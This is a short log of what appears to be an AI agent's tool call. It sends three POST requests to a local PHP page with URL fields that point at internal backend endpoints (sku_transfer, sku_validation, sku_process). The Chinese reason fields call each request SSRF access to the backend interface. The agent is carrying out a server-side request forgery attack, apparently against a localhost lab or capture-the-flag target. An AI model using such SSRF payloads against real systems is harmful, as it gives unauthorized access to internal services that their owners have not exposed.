# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssrf_sku_transfer","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer"},"method":"POST","save-packet":true,"timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"SSRF 访问后端 /sku_transfer 接口","tool_name":"do_http_request"},{"identifier":"ssrf_sku_validation","params":{"form":{"url":"http://127.0.0.1:4455/sku_validation"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"SSRF 访问后端 /sku_validation 接口","tool_name":"do_http_request"},{"identifier":"ssrf_sku_process","params":{"form":{"url":"http://127.0.0.1:4455/sku_process"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"SSRF 访问后端 /sku_process 接口","tool_name":"do_http_request"}]}
```

